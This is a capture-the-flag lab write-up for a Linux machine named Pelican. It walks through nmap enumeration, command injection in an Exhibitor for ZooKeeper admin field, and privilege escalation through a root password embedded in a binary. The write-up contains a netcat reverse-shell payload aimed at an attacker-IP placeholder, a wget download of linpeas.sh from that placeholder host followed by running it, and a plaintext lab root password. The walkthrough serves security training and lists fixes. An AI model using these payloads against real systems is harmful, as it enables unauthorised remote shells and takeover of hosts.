# Pelican

## 1. Machine Information

* **Target IP:** `192.168.x.98`
* **OS:** Linux
* **Difficulty:** Intermediate
- **Attack Summary:** 
    Command injection on **Exhibitor for ZooKeeper v1.0** (`java.env script` field) via `$(<command>)` yielded a reverse shell as `charles`, and inspecting the root-owned `/usr/bin/password-store` binary with `strings` exposed the `root` password (`ClogKingpinInning731`) for privilege escalation via `su`. 

---

## 2. Initial Access

- **Vulnerability Explanation:** 
    Exhibitor for ZooKeeper v1.0 exposes an administrative interface where the `java.env script` field is vulnerable to OS command injection via `$(<command>)`, allowing arbitrary command execution on the host (`pelican`) as `charles`.
- **Vulnerability Fix:** 
    Restrict network access to the Exhibitor administrative interface, sanitize or avoid executing unsanitized user input in `java.env script`, and upgrade/patch affected components where applicable.
- **Severity:** Critical
- **Steps to reproduce the attack:** 
    Ran a full TCP port scan with `nmap`, discovering Exhibitor redirecting to `http://192.168.x.98:8080/exhibitor/v1/ui/index.html`. Checked `searchsploit` for Exhibitor exploits, started a Netcat listener, and injected a reverse shell payload using `$(<command>)` in the `java.env script` field to gain a shell as `charles`.

## 3. Service Enumeration

| IP Address | Ports Open |
| :--- | :--- |
| `192.168.x.98` | TCP: 22, 139, 445, 631, 2181, 2222, 8080, 8081, 39605 |

```bash
nmap -sV -sC -A -T4 --open -p- 192.168.x.98 -oN nmap-192.168.x.98.txt
```

```text
# Nmap 7.99 scan initiated Tue Oct 20 06:25:25 2026 as: /usr/lib/nmap/nmap --privileged -sV -sC -A -T4 --open -p- -oN nmap-192.168.x.98.txt 192.168.206.98
Nmap scan report for 192.168.206.98
Host is up (0.043s latency).
Not shown: 65526 closed tcp ports (reset)
PORT      STATE SERVICE     VERSION
22/tcp    open  ssh         OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey: 
|   2048 a8:e1:60:68:be:f5:8e:70:70:54:b4:27:ee:9a:7e:7f (RSA)
|   256 bb:99:9a:45:3f:35:0b:b3:49:e6:cf:11:49:87:8d:94 (ECDSA)
|_  256 f2:eb:fc:45:d7:e9:80:77:66:a3:93:53:de:00:57:9c (ED25519)
139/tcp   open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp   open  netbios-ssn Samba smbd 4.9.5-Debian (workgroup: WORKGROUP)
631/tcp   open  ipp         CUPS 2.2
|_http-title: Forbidden - CUPS v2.2.10
| http-methods: 
|_  Potentially risky methods: PUT
|_http-server-header: CUPS/2.2 IPP/2.1
2181/tcp  open  zookeeper   Zookeeper 3.4.6-1569965 (Built on 02/20/2014)
2222/tcp  open  ssh         OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey: 
|   2048 a8:e1:60:68:be:f5:8e:70:70:54:b4:27:ee:9a:7e:7f (RSA)
|   256 bb:99:9a:45:3f:35:0b:b3:49:e6:cf:11:49:87:8d:94 (ECDSA)
|_  256 f2:eb:fc:45:d7:e9:80:77:66:a3:93:53:de:00:57:9c (ED25519)
8080/tcp  open  http        Jetty 1.0
|_http-title: Error 404 Not Found
|_http-server-header: Jetty(1.0)
8081/tcp  open  http        nginx 1.14.2
|_http-server-header: nginx/1.14.2
|_http-title: Did not follow redirect to http://192.168.206.98:8080/exhibitor/v1/ui/index.html
39605/tcp open  java-rmi    Java RMI
Device type: general purpose|router
Running: Linux 5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 5.0 - 5.14, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 4 hops
Service Info: Host: PELICAN; OS: Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
|_clock-skew: mean: 1h19m59s, deviation: 2h18m33s, median: 0s
| smb-os-discovery: 
|   OS: Windows 6.1 (Samba 4.9.5-Debian)
|   Computer name: pelican
|   NetBIOS computer name: PELICAN\x00
|   Domain name: \x00
|   FQDN: pelican
|_  System time: 2026-10-19T19:25:59-04:00
| smb2-time: 
|   date: 2026-10-19T23:25:59
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required

TRACEROUTE (using port 443/tcp)
HOP RTT      ADDRESS
1   41.99 ms 192.168.45.1
2   41.91 ms 192.168.45.254
3   42.05 ms 192.168.251.1
4   42.15 ms 192.168.206.98

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Tue Oct 20 06:26:05 2026 -- 1 IP address (1 host up) scanned in 40.60 seconds
```

## 4. Initial Access - Command Injection to RCE

1. Searching for Exhibitor for ZooKeeper vulnerabilities with `searchsploit` reveals:
    ```bash
    searchsploit exhibitor
    ```
    ![Searchsploit Exhibitor results](./assets/1-searchsploit.png)

2. The vulnerability can be exploited by injecting commands via `$(<command>)` inside the `java.env script` field.
    ```bash
    $(/bin/nc -e /bin/sh <Attacker-IP> <Port> &)
    ```

3. Open a listener and execute the command injection payload:
    ```bash
    rlwrap nc -lvnp <Port>
    ```
    ![Exploit command injection](./assets/2-command-injection.png)

4. Successfully established a connection to the target machine:
    ![Connection established to target](./assets/3-target-connection.png)

5. Local.txt value:
    ```bash
    cat /home/charles/local.txt && whoami && id && hostname && ip addr show
    ```
    ![local.txt](./assets/4-local.png)

---

## 5. Privilege Escalation
- **Explanation:** A root-owned process (`/usr/bin/password-store`) runs on the system and embeds clear-text credentials for the `root` account (`ClogKingpinInning731`) directly inside the binary. Because the binary is readable/inspectable in the local environment, an authenticated user (`charles`) can extract the `root` password via `strings` and escalate privileges to `root`.
- **Vulnerability Fix:** Remove hardcoded or embedded passwords from binaries and scripts; store secrets in a properly protected secret manager or restricted credential store with strict file permissions. Enforce strong, unique credentials and rotate the compromised `root` password immediately, while auditing running root processes and restricting unnecessary `su`/authentication exposure where appropriate.
- **Severity:** Critical
- **Steps to reproduce the attack:** After gaining a shell as `charles`, local enumeration (such as running `linpeas.sh`) identified `/usr/bin/password-store` running as `root`. Running `strings /usr/bin/password-store` exposed `Password: root:` followed by `ClogKingpinInning731`. Switching users with `su root` and supplying that password yielded an interactive `root@pelican` shell.


1. Download and run `linpeas.sh` on the target machine to perform local enumeration:
    ```bash
    wget http://<ATTACKER_IP>:<PORT>/linpeas.sh -O linpeas.sh
    chmod +x linpeas.sh
    ./linpeas.sh
    ```
2. Running `linpeas.sh` reveals a process running as root: `/usr/bin/password-store`
    ![Root process password-store found via linpeas](./assets/5-password-store-process.png)

3. Running `strings` on `/usr/bin/password-store` reveals the `root` password:

    ```bash
    strings /usr/bin/password-store
    ```
    ![Root password found via strings on password-store](./assets/6-strings-password-store.png)

4. Switching to root and enter the password `ClogKingpinInning731`:

    ![Root shell obtained via su](./assets/7-root-shell.png)

---

## 6. Post-Exploitation

Proof.txt value:
```bash
cat /root/proof.txt && whoami && hostname && ip addr show
```

![proof](./assets/8-proof.png)